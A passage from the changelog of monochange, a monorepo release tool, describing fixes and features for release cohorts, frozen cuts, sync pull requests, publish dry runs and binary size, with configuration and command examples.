- `PrepareRelease` still writes locally before the check: versions, changelogs, and deleted changesets stay uncommitted in the checkout. Running the same command again reuses that prepared release as long as the commit, configuration, and files stay the same. Once any of them changes, `PrepareRelease` stops with an error if one of the cohort's committed changesets is deleted in the checkout, because releasing without it could close or overwrite the pull request. Use a fresh checkout for each run, as CI jobs do, or restore every file the earlier run changed, not only the changesets. To drop a changeset from the release, commit its deletion. Dry runs and other cohorts are not stopped.
- File contents in the pull request are not compared, so a release commit that was amended by hand but kept its message is left as it is. Use `--refresh` to replace it.

The release cohorts section of the configuration guide describes these conditions.

#### Add the pull request number and URL to release request JSON

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1041](https://github.com/monochange/monochange/pull/1041)

Workflows can now read which pull request a release command created or updated, without looking it up through the provider's API. The existing `release_request` object in the JSON output has two new keys, `number` and `url`:

```bash
monochange run release-pr --format json --jq .release_request
```

```json
{
	"head_branch": "monochange/release/release-pr",
	"number": 7,
	"url": "https://github.com/acme/widgets/pull/7"
}
```

The example leaves out the other fields, which stay the same. The keys are there for created, updated, and unchanged pull requests, for rolling release requests, frozen cuts, and the sync pull request, and with the local and the hosted backend. They are missing in a dry run, or when the provider did not return them. Text output has not changed.

### 🐛 Fixed

#### Check for breaking changes before writing release notes or merging

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #978](https://github.com/monochange/monochange/pull/978)

The agent skill and instructions generated by `monochange subagents` now ask agents to classify the exact pull request revision before drafting changesets and to repeat the check after each push. A confirmed break needs a dedicated migration note. A disputed finding needs evidence committed with the change and written maintainer review of that revision. Agents can follow the same review steps with reports from older monochange versions by reading their package-level evidence.

#### Size-optimize the distribution build for the published CLI and CI

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1026](https://github.com/monochange/monochange/pull/1026)

The `monochange` binary now builds with `opt-level = "z"` in `[profile.dist]`, reducing its size for release artifacts and the CI binary-size budget check. Build and verification commands are unchanged:

```bash
cargo build --profile dist --locked -p monochange --bin monochange
node scripts/binary-size.ts check --bin target/dist/monochange
```

No source or configuration migration is required.

#### Lead `monochange cohorts --help` with a rolling setup

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1012](https://github.com/monochange/monochange/pull/1012)

The help text used to open with a `[cohort.<id>.pull_requests.cut]` branch template. It now opens with the smallest setup that works:

```toml
[cohort.backend]
members = ["server"]

[cohort.frontend]
members = ["web"]
```

Packages and groups that no cohort lists stay in the built-in `default` cohort. The help then gives the commands to run after your last edit, before you prepare a release:

```bash
monochange step validate
monochange cohorts list --format json
monochange preview --cohort all --format json
```

`monochange step validate` has no `--format` option, which the help and the release cohorts guide now say. The help still covers inherited pull request settings and `cross_cohort_bumps`.

#### Never overwrite a merged frozen release that is not tagged yet

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1038](https://github.com/monochange/monochange/pull/1038)

With `strategy = "cut"`, a release run that started between the merge of a cut pull request and `tag-release` planned the same version again. It force-pushed the frozen `release/<cut_id>` branch back to `main`, which removed the merged release commit from it, and opened a second pull request. This affected repositories with and without release cohorts.

`PrepareRelease` now looks for release records on the cohort's frozen branches of `origin` before it changes anything. `CommitRelease` with the hosted backend and `OpenReleaseRequest` check again before they write.

- **Scheduled and push-triggered runs** skip the release, exit with code 0, and print a warning. JSON output has a new `untagged_cut` object with `branch`, `commit`, `cohort`, `tags`, and `next_command`.
- **Runs with `--refresh` or `--from`** fail with the same message.
- **Separate processes** behave the same: without a prepared release, `monochange step commit-release` and `monochange step open-release-request` skip the merged release too, instead of failing because `PrepareRelease` did not run. A skipped `PrepareRelease` discards the prepared release that an earlier run saved.

To continue, tag and publish the merged release:

```bash
monochange step tag-release --from <release-commit>
```

To drop it instead, delete its frozen branch on `origin`. A frozen branch without a release, left by a closed pull request, is still reused.

- **Pushes are atomic:** the local backend pushes the frozen branch and the head branch together, and only if both are still at the commits it checked. A merge during the run makes the push fail, and neither branch changes.
- **`origin` must be readable:** a real run fails if it cannot read `origin`, or if a release is tagged there but the checkout does not have the tag. Use `fetch-depth: 0`. In GitHub Actions, git can use `GITHUB_TOKEN` to read `origin`, so hosted workflows can keep `persist-credentials: false`. Cohorts with rolling releases need no extra request.
- **Hosted app:** it now refuses to replace a frozen branch that contains the merged release, also for older CLI versions.

#### Classify pull requests more than twice as fast

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #990](https://github.com/monochange/monochange/pull/990)

`monochange change classify` spends far less time waiting for git and parsing Rust. Classifying eight commits of the monochange repository starts 38 git processes instead of 261 and uses about 40% of the CPU time it did before. `monochange step affected-packages --verify` starts 11 git processes for the same range instead of 36. Reports are unchanged.

Each comparison now reads the files of every changed package through one `git cat-file --batch` process. A Rust file that is identical in several comparisons is parsed once, and tags that point to the same release commit are compared once.

Classifying uncommitted changes also reuses the file times in the repository's own index. Git then reads only the edited files instead of the whole repository.

#### Discover packages faster in repositories with many Cargo workspaces

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #990](https://github.com/monochange/monochange/pull/990)

`monochange step discover --format json` takes about 40% less time in a repository with 190 nested Cargo workspaces, and `monochange versions` and `monochange preview` share part of the gain. Discovery used to check the order of the complete manifest list again for every workspace. It now checks once and gives each workspace only its own manifests.

The JSON report is written straight from the discovered packages instead of being copied in memory first. Its contents and key order stay the same.

#### Paginate the active cut pull request lookup

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #985](https://github.com/monochange/monochange/pull/985)

`find_active_cut_pull_request` now requests open pull requests 100 at a time and keeps paging until it finds the matching open cut PR or reaches the last page. Previously it read only the first 50 open pull requests, so a repository with more than 50 open PRs could miss its active cut and open a duplicate cut branch.

The branch-prefix and cut-metadata matching rules are unchanged. The lookup still stops as soon as it finds the first match, now including matches beyond the first page.

#### Stop publish dry runs from uploading Python packages and tagging Go modules

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1045](https://github.com/monochange/monochange/pull/1045)

`monochange publish packages --dry-run` and `monochange publish readiness` ran the real publish command for packages on PyPI and Go modules, then reported them as planned. With working PyPI credentials that uploaded the release. For a Go module it created the git tag locally, and a later real publish from the same clone then failed because the tag already existed.

Both commands now publish nothing for these packages. The `command` field of the JSON report shows what they run instead:

```text
# before
sh -c uv build --out-dir dist && uv publish --trusted-publishing always dist/*
git tag api/v1.2.3

# after
sh -c uv build --out-dir dist
git tag --list api/v1.2.3
```

If you ran either command in a repository with Python packages or Go modules, check PyPI for a version you didn't mean to release, and `git tag --list` for tags you didn't create.

#### Stop readiness artifacts from planning every package

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1002](https://github.com/monochange/monochange/pull/1002)

`monochange step plan-publish-rate-limits --readiness <path>` planned every package when the artifact approved none of them. A pipeline that publishes the planned batches could then publish packages that readiness had blocked. `--package` did not prevent this, and `--all` widened the plan to every configured package.

The command now fails when every selected package is blocked in the artifact or in the fresh check:

```text
error[config.invalid]: no selected package is ready to publish in both the readiness artifact and the current check; run `monochange publish readiness --from HEAD --output <PATH>` and resolve its findings first
```

When the release publishes none of the selected packages, the plan is empty and the command succeeds. Plans without `--readiness` still cover every package by default.

#### Route sticky cut lookups through cohort-scoped discovery in CLI release steps

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1017](https://github.com/monochange/monochange/pull/1017)

`PrepareRelease`, `CommitRelease`, and `OpenReleaseRequest` (including `--banner-only`) now route active frozen cut lookups through `monochange_github::find_active_cohort_cut_pull_request` whenever `[cohort.*]` is declared, including for the implicit `default` cohort.

- **Per-cohort effective settings:** sticky decisions and status banner updates read `strategy`, `cut.trigger`, `cut.source_commit`, `cut.status_banner`, `cut.refresh_command`, and `cut.branch_template` from `cohort::effective_source`, so a sibling cohort's open cut never suppresses a rolling cohort or gets patched by `--banner-only`.
- **Fail closed on invalid cut metadata:** malformed, mismatched, or duplicate cohort cut metadata returned by scoped lookup surfaces its diagnostic error directly (including in dry-run) instead of falling back to unscoped lookup.
- **No cross-cohort sticky state bleed:** `CutExecutionContext` scopes cached active-cut lookup and sticky banner state to the selected cohort, clearing stale sticky state when a subsequent step selects another cohort.
- **Legacy workspaces unchanged:** repositories without `[cohort.*]` keep the existing unscoped lookup and dry-run fallback behavior.

#### Route cohort frozen-cut commits through validated cohort cut branches

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1021](https://github.com/monochange/monochange/pull/1021)

`commit_release_for_cohort` and `hosted_commit_release_for_cohort` now run a shared preflight for workspaces with `[cohort.*]` declarations (covering both named cohorts and the implicit `default` cohort) instead of calling unscoped `resolve_cut_branches`.

- **Consistent cohort cut branches across backends:** both local and hosted `CommitRelease` paths resolve cut branches with `monochange_hosting::cut::resolve_cohort_cut_branches` against the cohort's effective source configuration, manifest, and selector—matching `build_cohort_source_change_request`, keeping same-version sibling cohorts isolated, and honoring per-cohort overrides (`branch_prefix`, `base`, and `cut.branch_template`).
- **Prepared frozen base and checkout alignment before side effects:** configured cohort cuts require a valid prepared `cut_base_commit` and verify real-checkout alignment with `verify_cut_workspace_alignment` before any release record writes, deduplication, staging, branch updates, tree uploads, or hosted/provider network requests. Dry-run commits with a legitimate historical base preserve the original `HEAD`.
- **Legacy and rolling behavior preserved:** workspaces without `[cohort.*]` keep legacy unscoped cut branch resolution and `HEAD` base fallback, and rolling cohorts remain unchanged.

#### Preserve exact original length when shortening cohort release requests

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1018](https://github.com/monochange/monochange/pull/1018)

Cohort release pull requests now report the true character count of the full body before shortening, so body-limit warnings and truncation metadata no longer carry an off-by-one error. Standard prepared release bodies reserve only their heading layout, keeping exact-fit requests complete and honoring body limits when truncation removes the heading.

`monochange_hosting::cohort` adds `build_prepared_cohort_change_request_with_fingerprint` for callers whose builder renders the standard prepared-release heading. Existing generic builders keep their worst-case reservation and custom layout, while the prepared-body builder budgets only the standard header overhead. Provider crates keep their interfaces and inherit the corrected prepared-body handling:

```rust
use monochange_hosting::cohort::build_prepared_cohort_change_request_with_fingerprint;

let request = build_prepared_cohort_change_request_with_fingerprint(
    &source,
    &cohort,
    &upstreams,
    None,
    |bounded| build_source_change_request(bounded, &manifest),
)?;
```

#### Scope cut cleanup and publish retries to the released cohort

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1025](https://github.com/monochange/monochange/pull/1025)

`PublishRelease`, `PublishPackages`, and publish branch verification now resolve cohort-specific pull request settings and cut branch templates from the actual prepared or discovered release instead of using global `[source.pull_requests]` settings and unscoped default-cohort discovery.

- **Cohort-scoped `PublishRelease` cleanup:** `PublishRelease` derives its effective source through `cohort::effective_source` (preserving `draft` and `latest` badge policy) and preflights `resolve_cohort_cut_branches` before any provider writes whenever `[cohort.*]` is configured. Only the releasing cohort's own cut base branch is eligible for `retention = "delete"` cleanup, including per-cohort overrides and the implicit `default` cohort, and only when the published ref carries attributable exact-commit cut metadata (never from ancestor, ambiguous, synced, or mismatching records). A `strategy = "rolling"` or `retention = "keep"` override under global cut never deletes a branch.
- **Fail-safe preflight checks:** unknown or invalid configured cohort identities, mismatched refs, and invalid cut branch templates fail before any provider release creation or branch deletion runs.
- **Consistent deleted-cut retry verification:** `PublishRelease` and `PublishPackages` share cohort-aware `verify_release_ref_for_publish`, requiring a single exact-commit non-sync release record for a configured cohort whose effective strategy is `cut` with `retention = "delete"`, a matching published tag, valid `cut_base_commit` ancestry, and an allowed cut branch pattern, with no fallback to sibling or `default` records.
- **Unchanged legacy behavior:** workspaces without `[cohort.*]` retain unscoped cut branch behavior, and existing publish branch and checkout safety checks remain enforced.

#### Scope the sticky cut status banner to one release cohort

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1016](https://github.com/monochange/monochange/pull/1016)

The status banner of a frozen cut can now report only what matters to the cohort that owns the cut. With `[cohort.*]` configured, a merge that only touches another cohort no longer makes the cut look outdated.

For a cut of the `backend` cohort, after one backend merge and two frontend merges:

```md
<!-- before -->

**3 newer commits** (3 changesets) on `main` since this cut.

<!-- after -->

**1 newer commit** (1 changeset) on `main` since this cut.
```

The banner applies these rules when cohorts are configured:

- A commit counts once if it touches a path of one of the cohort's packages, or one of the changesets that the banner lists. Package paths follow `path`, `additional_paths`, and `ignored_paths`. A merge commit only counts for changes that none of its parents have.
- A changeset is listed if it was added or modified since the cut and its targets belong to the cohort. Changesets that an unsynced release already consumed stay hidden.
- Changesets are read from the source branch, not from the checkout, so local edits do not change the banner. A changeset that cannot be parsed there is an error, because its cohort is unknown.

Workspaces without cohorts keep the same banner, and `status_banner = false` still turns it off.

#### Seed cut-owner manifest baselines from their own cohort strategy

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1022](https://github.com/monochange/monochange/pull/1022)

Release planning now resolves git-tag version seeding from each package or group owner's cohort instead of the global `[source.pull_requests]` strategy. A newer published tag can advance a manifest-based owner in a cut cohort even when another cohort, including the selected rolling cohort, is being prepared, while a rolling cohort override under a global cut is no longer advanced by inherited cut behavior or unrelated tags.

```toml
[source.pull_requests]
strategy = "rolling"

[cohort.backend]
members = ["api"]

[cohort.backend.pull_requests]
strategy = "cut"
```

Tag-sourced packages (`version_source = "tag"` or tag-versioned ecosystems such as Go) still seed regardless of cohort strategy, with configured initial versions when no matching tag exists. Existing versions are never downgraded, tag-disabled owners stay unchanged, owner tag formats are preserved, and workspaces without `[cohort.*]` or with all rolling cohorts keep their prior behavior.

#### Preserve the selected cohort when preparing from a historical cut commit

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1019](https://github.com/monochange/monochange/pull/1019)

Preparing a release from a historical cut base commit now keeps the selected cohort and loads workspace configuration and cohort ownership from that snapshot instead of falling back to the `default` cohort.

Both dry-run temporary worktrees and detached real checkouts load the snapshot through `load_workspace_configuration_with_cohorts` and plan through `prepare_release_execution_with_loaded_for_cohort`:

- Historical cohort ownership is respected, including packages moved between cohorts or out of the implicit `default` cohort after the cut base commit.
- Planning fails closed when a requested named cohort is absent from the snapshot or when a cohort-enabled workspace cuts from a commit without `monochange.toml`.
- Legacy workspaces without `[cohort.*]` keep the no-cohort configuration fallback, and snapshot configs that omit `source.api_url` continue inheriting the caller's fallback API URL.
- Dry-run path normalization now rebases `handoff_changesets` alongside other execution paths so temporary worktree paths do not leak out of dry-run output, and dirty-worktree rejection still runs before detached checkout writes.

No configuration changes or migrations are required.

#### Recognize a current cohort pull request that the hosted app published

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1011](https://github.com/monochange/monochange/pull/1011)

With `backend = "hosted"`, `CommitRelease` and `OpenReleaseRequest` now leave a rolling cohort's unchanged GitHub pull request alone. Before, every run made a new commit and updated the pull request, which restarted its checks. The monochange app ends each pull request body with a signature line, and the comparison treated that line as an edit:

```text
<!-- monochange-release-pr:v1:<64 lowercase hex characters> -->
```

The comparison now accepts exactly one such line at the end of the body when the hosted backend opens the release request, whether you select it with `backend` or `MONOCHANGE_RELEASE_BACKEND`. The `commit_backend` of `CommitRelease` does not matter. Any other difference in the body still updates the pull request, and so does `--refresh`. The local backend still requires an identical body. No configuration change is needed.

In `monochange_github`, call `find_current_hosted_cohort_pull_request` for requests that the app publishes. It takes the same arguments as `find_current_cohort_pull_request`, which still requires an identical body:

```rust
let current =
	find_current_hosted_cohort_pull_request(&source, &request, &cohort, Some(&base_sha)).await?;
```

The signature line is only checked for its format, because only the app can verify it. A returned pull request number is not proof that the app opened the pull request. The app still verifies the signature before it updates one.

#### Show how to authenticate a release job for each cohort

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1007](https://github.com/monochange/monochange/pull/1007)

The configuration guide now has a GitHub Actions matrix job to copy that sets `GITHUB_TOKEN` on the release step. Granting `pull-requests: write` was not enough: without the token, the job of a cohort with nothing to release failed, even with `backend = "hosted"`.

If your cohort matrix sets only permissions, add the token to the step that runs monochange:

```yaml
- run: monochange run release-pr --cohort "$COHORT"
  env:
    COHORT: ${{ matrix.cohort }}
    GITHUB_TOKEN: ${{ github.token }}
```

The guide also lists what the local and hosted backends each need for permissions, checkout, and git identity.

#### Start release cohort setup from a working example

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1009](https://github.com/monochange/monochange/pull/1009)

The release cohorts guide used to open with `strategy = "cut"`. It now opens with a complete rolling setup for a backend, a frontend, and an SDK group:

```toml
[group.sdk]
packages = ["sdk-js", "sdk-react"]
version_format = "primary"

[cohort.backend]
members = ["server"]

[cohort.frontend]
members = ["web"]

[cohort.sdk]
members = ["sdk"] # the group id, not its packages
```

Packages that no cohort lists stay in the `default` cohort. You do not need to repeat `strategy = "rolling"` or set `latest = true`: cohorts inherit `[source.pull_requests]`, and the `Latest` badge follows the `version_format = "primary"` owner.

The guide then gives the commands to check the setup without changing release files, including how to preview the other cohorts when a dependency blocks one:

```bash
monochange step validate
monochange cohorts list
monochange preview --cohort all --format json
```

It also explains how pending cohorts differ from affected ones, and when `--refresh` works. The agent skill now routes requests for independent release tracks or separate release pull requests straight to this section.

#### Teach the agent skill to set up release cohorts and fix its frozen cut example

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1033](https://github.com/monochange/monochange/pull/1033)

`monochange skill read release-workflows` now tells an agent when separate release pull requests are worth it, how to set them up step by step, what to check afterwards, and which GitHub Actions jobs need a shared concurrency group. `monochange skill read configuration` lists every cohort key with its default.

The frozen cut example set `branch_prefix` under `[source.pull_requests.cut]`, where that key does not exist. If you copied it, use `branch_template`:

```toml
# before
[source.pull_requests.cut]
branch_prefix = "release"

# after
[source.pull_requests.cut]
branch_template = "release/{{ cut_id }}"
```

The example now also includes the release command and the `[source.releases].branches` setting that cuts need.

#### Cover every release cohort in one sync pull request

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1030](https://github.com/monochange/monochange/pull/1030)

In a workspace with `[cohort.*]` tables, `SyncRelease` and `OpenSyncRequest` now describe and replay every published, unsynced release on the single sync branch. The pull request title and commit subject list one tag per release, oldest first:

```text
chore(release): sync api/v1.1.0, tool/v1.1.0 to main
```

`{{ cut_id }}`, `{{ tag }}`, and `{{ version }}` in `[source.pull_requests.sync].title` all render as that list. A title longer than 255 bytes keeps the first tags that fit and ends the list with `and N more`. The body and the text report always list each release with its tag, cohort, and commit.

The JSON report gains three optional fields. Existing fields, including `cut_id`, keep their meaning:

```json
{
	"releases": [
		{ "tag": "api/v1.1.0", "cohort": "backend", "commit": "63dbabc…" },
		{ "tag": "tool/v1.1.0", "cohort": "default", "commit": "5e2e067…" }
	],
	"created_handoff_changesets": [".changeset/handoff-8abab201812d4df7.md"],
	"updated_prerelease_states": [".monochange/prerelease-state/backend.json"]
}
```

The sync also replays what each cohort's release changed:

- Handoff changesets reach the base branch, unless another release already consumed them.
- Each cohort's prerelease state is written, or removed when its series ended.
- A release no longer bumps another cohort's inherited `[workspace.package].version`, and a cohort that inherits it no longer loses its own bump.
- Dependency constraints in another cohort's manifests change only when they exclude the new version.
- Constraints on another cohort's packages that a release raised in its own manifests reach the base branch, unless the base branch changed them since the cut.
- Prerelease notes that the release kept out of a changelog stay out of it.

Without `[cohort.*]` tables, the title, branch, commit, body, and report are unchanged.

#### Select named and default cohort records for coalesced sync when cohorts are configured

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1030](https://github.com/monochange/monochange/pull/1030)

When `[cohort.*]` tables are configured in `monochange.toml`, `execute_sync_release` now selects unsynced published releases across both named and `default` cohorts instead of scanning only `default`-cohort records.

- **Opt-in all-cohort selection:** configured cohort workspaces use `collect_unsynced_published_releases_all_cohorts`, exact-commit any-cohort `--from` resolution (`discover_release_record_at_commit_any_cohort`), cohort-scoped record paths (`ReleasePaths::from_record_for_cohort`) even when cohorts share a semantic version, already-synced/merged `--from` skipping, and fail-closed rejection of malformed, ambiguous, ancestor, and sync-only inputs before any writes.
- **Unchanged legacy behavior:** workspaces without `[cohort.*]` keep default-only lenient tag collection, default-only `--from` discovery, and prior explicit `--from` reapplication semantics.

#### Discover unsynced release records across all release cohorts in one scan

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1020](https://github.com/monochange/monochange/pull/1020)

Frozen cut status banners previously scanned unsynced release tags twice—once for the active cohort and once for `default`—which missed already-consumed changesets when package ownership moved between two named cohorts.

- **All-cohort direct-commit lookup:** Adds `discover_release_record_at_commit_any_cohort` in `release_record` to load the release record on a commit at distance 0 across every cohort without falling back to ancestors and without silently preferring `default` over named cohorts when a commit holds conflicting non-sync records for multiple cohorts.
- **Single-scan all-cohort unsynced discovery:** Adds `collect_unsynced_published_releases_all_cohorts` in `release_cut` over the existing bounded-concurrency tag probe path. It deduplicates tag aliases per release commit, excludes merged, on-disk-synced, and sync commits, preserves `cohort` and `handoff_changesets`, and returns records in deterministic chronological order. Existing `collect_unsynced_published_releases` (default-only) and `collect_unsynced_published_releases_for_cohort` callers keep their current semantics.
- **Cohort banner consumed-changeset filter:** Updates `pending_cohort_changesets` to filter against all unsynced published releases from one scan while continuing to treat `handoff_changesets` created by a release as downstream work rather than deleted changesets.

#### Hold cohort handoffs back until the sync brings the upstream version

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1028](https://github.com/monochange/monochange/pull/1028)

When a cohort with `strategy = "cut"` releases a version that affects another cohort, the `.changeset/handoff-<hash>.md` file and the new version reach the base branch together, when the sync pull request is merged. The dependent cohort can release its own changes before that. It keeps the dependency constraints it has, so its release commit always resolves:

```toml
# crates/api/Cargo.toml, released while `sdk-core` 1.1.0 waits for the sync
[dependencies]
sdk-core = { path = "../sdk-core", version = "1.0.0" }
```

After the sync, the next release of the dependent cohort includes the handoff and raises the constraint. This is the same for rolling and cut cohorts. With `cross_cohort_bumps = "ignore"` there is no handoff, but a release still keeps its constraints until the new upstream version is on the base branch.

`monochange cohorts list` names the handoffs that wait, and preparing a release prints a warning for each one it leaves out:

```text
Handoffs waiting for the sync pull request (1)
  backend: .changeset/handoff-48972953cde4743b.md from v1.1.0
```

`cohorts list --format json` and `cohorts affected --format json` report them beside `cohorts`, sorted by cohort and path. The field is omitted when there are none:

```json
{
	"waiting_handoffs": [
		{
			"cohort": "backend",
			"path": ".changeset/handoff-48972953cde4743b.md",
			"release": "v1.1.0"
		}
	]
}
```

A handoff that a release record on the base branch already lists is never planned or listed again.

#### Scope unsynced release planning and cleanup to the selected cohort

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1023](https://github.com/monochange/monochange/pull/1023)

Release preparation in `prepare_cohort_release_execution` previously keyed unsynced tag discovery off `[source.pull_requests].strategy = "cut"`, read only default-cohort release records, replayed every unsynced changelog entry, and deleted every stale consumed changeset across the workspace.

- **Single-scan all-cohort unsynced discovery:** Configured cohort workspaces where any cohort (including the implicit `default` cohort) effectively uses `strategy = "cut"` now call `collect_unsynced_published_releases_all_cohorts` once per plan, so rolling cohorts also skip changesets already consumed by unsynced releases while continuing to treat `handoff_changesets` created by a release as downstream work rather than consumed notes. Unconfigured workspaces and all-rolling cohort workspaces retain their previous behavior.
- **Positive-ownership changelog carry-forward:** Cohort-configured planning carries forward only same-cohort unsynced records whose changelog entry owner still belongs to the selected cohort and whose currently configured default or named output path (including `{{ path }}`, `{{ id }}`, and `{{ version }}` templates rendered from the record's release version) matches the entry path. Sibling changelogs, moved-ownership files, and disabled or relocated outputs are skipped.
- **Safely attributed stale changeset cleanup:** Cohort-configured planning deletes an already-consumed stale changeset only when every unsynced release record that consumed it belongs to the selected cohort and the file on disk still parses cleanly with targets exclusively owned by that cohort. Sibling notes, files whose ownership moved, and unattributable files are left on disk for `sync-release`.

#### Keep unsynced versions in the next release cut

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1039](https://github.com/monochange/monochange/pull/1039)

With `strategy = "cut"`, a second cut before the sync could require a version that its own commit did not contain, so builds of that commit failed. This happened with and without `[cohort.*]` tables.

For example, the first cut releases `worker` 1.1.0, and the second cut releases only `api`, which depends on `worker`:

```toml
# crates/api/Cargo.toml in the second cut
worker = { path = "../worker", version = "1.1.0" }

# crates/worker/Cargo.toml in the second cut, before
version = "1.0.0"

# after
version = "1.1.0"
```

`PrepareRelease` now writes the versions that earlier cuts published, and that the base branch does not have yet, into the manifests, `versioned_files`, and lockfiles of the new cut. `worker` is not released again: the release record, tags, publish targets, and release notes of the second cut name only `api`. The pull request lists the additional manifests under its changed files.

With release cohorts, a cut only adds the versions of its own cohort. Packages with `version_source = "tag"`, and prereleases with `write_manifests = false`, keep the version in their manifest.

#### Sync the versioned files of a released group

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1039](https://github.com/monochange/monochange/pull/1039)

With `strategy = "cut"`, the sync pull request left the files in `[group.<id>].versioned_files` at their old version, while the manifests of the group moved on. This happened with and without `[cohort.*]` tables.

```toml
[group.sdk]
packages = ["sdk-core", "sdk-js"]
versioned_files = [
	{ path = "docs/install.md", regex = 'sdk@(?<version>\d+\.\d+\.\d+)' },
]
```

`SyncRelease` and `OpenSyncRequest` now update these files to the published version of the group, together with the manifests of its members. The files stay as they are when the base branch already has a newer version of a member, when the versions of the group only live in tags, and with `sync.mode = "bookkeeping_only"`.

The sync also renders `value_template` entries with the values and the date of the published release, for packages and groups. Before, a template such as `{{ identity }}+{{ build }}` on a package stopped the sync with an "unresolved" error.

- **Keep the field order of `prepare-release --format json`.** `monochange step prepare-release --format json` prints `command`, `dry_run`, and `version` first, in the same order as releases before `[cohort.*]` support. Cohort planning had sorted the fields alphabetically, also in workspaces without cohorts. The values did not change. _Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1036](https://github.com/monochange/monochange/pull/1036)

#### Print JSON when a banner update finds no open cut

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1041](https://github.com/monochange/monochange/pull/1041)

Scripts that parse the output of a banner update no longer fail when there is nothing to update. Without an open cut, or for a cohort that does not use `strategy = "cut"`, this command printed plain text:

```bash
monochange step open-release-request --banner-only --format json
```

```text
Log
  skipped banner update: no open cut pull request was found
```

It now prints the same JSON object as with an open cut:

```json
{
	"active_cut_pr": null,
	"command": "step open-release-request",
	"command_logs": ["skipped banner update: no open cut pull request was found"],
	"dry_run": false,
	"release_request": null,
	"release_request_result": null
}
```

#### Auto-merge `merge_pr` sync pull requests with a merge commit

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1040](https://github.com/monochange/monochange/pull/1040)

With `sync.mode = "merge_pr"` and `sync.auto_merge = true`, GitHub squashed the sync pull request. That dropped the link between the release commit and `main`, so `git describe --tags` and `git log --decorate` on `main` did not show the release tag, which is the reason to choose `merge_pr`.

monochange now asks GitHub for a merge commit in this mode, also when you choose it with `open-sync-request --mode merge_pr`. Release pull requests and the other sync modes are still squashed.

```toml
[source.pull_requests.sync]
mode = "merge_pr"
auto_merge = true
```

**Action needed:** the repository settings must allow merge commits. Otherwise GitHub rejects the auto-merge request and the step fails. The [frozen release cuts guide](https://monochange.dev/book/guide/16-frozen-release-cuts) now mentions this.

#### Sync frozen releases from the same day in version order

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1040](https://github.com/monochange/monochange/pull/1040)

When several frozen releases had the same creation time, `sync-release` sorted them by the text of their tags. `v1.10.0` came before `v1.9.0`, so the sync pull request was named after `v1.9.0` and the changelog showed 1.9.0 above 1.10.0.

This affects repositories that set `MONOCHANGE_RELEASE_DATE` to a day and release twice on that day. Such releases are now sorted by version. Releases with different creation times keep their order.

#### Show agents how to require a fully ready release

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1003](https://github.com/monochange/monochange/pull/1003)

The bundled skill's `reference` topic now includes a copyable CI gate for a whole recorded release. Agents previously added a second package list, or checked only for `upstream_version_missing` and let failed registry lookups reach publish planning.

The gate stops the job unless the saved readiness report is ready as a whole:

```bash
jq -e '.status == "ready"' "$readiness" >/dev/null
```

Read the full example with `monochange skill read reference`.

<details>
<summary><strong>🔨 Refactor</strong></summary>

- **Reduce the compiled size of release planning lookups.** Release planning builds many lookup maps for packages, groups, planned versions, and file contents. Collecting each one into a `BTreeMap` compiles a separate merge sort at every call site, so both crates now use small shared helpers that add one entry at a time. This removes about 226 kB from the Linux `monochange` binary and leaves less code in programs that embed `monochange_graph`. Release plans, their order, and command output are unchanged, and there is nothing to migrate. _Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1004](https://github.com/monochange/monochange/pull/1004)

#### Prepare release requests for cohort-owned frozen cuts

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #1015](https://github.com/monochange/monochange/pull/1015)

monochange can now build the pull request of a frozen release cut that belongs to one release cohort.

The request uses the cut branches that `monochange cohorts list` reports, and its body records the cohort and the commit the cut is frozen at. A `max_body_chars` that is too small for this information is an error, so only release notes are ever shortened. Rolling cohorts and cuts in workspaces without cohorts work as before, and there is nothing to migrate.

</details>

## [0.27.0](https://github.com/monochange/monochange/releases/tag/v0.27.0) (2026-12-14)

### 💥 Breaking Change

#### Reduce `monochange` CLI binary size by 2.23 MiB (-14.4%) and enforce a CI size budget

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #970](https://github.com/monochange/monochange/pull/970)

Replace heavy single-purpose dependencies and duplicate serde monomorphizations in the `monochange` binary while keeping full functional and snapshot parity:

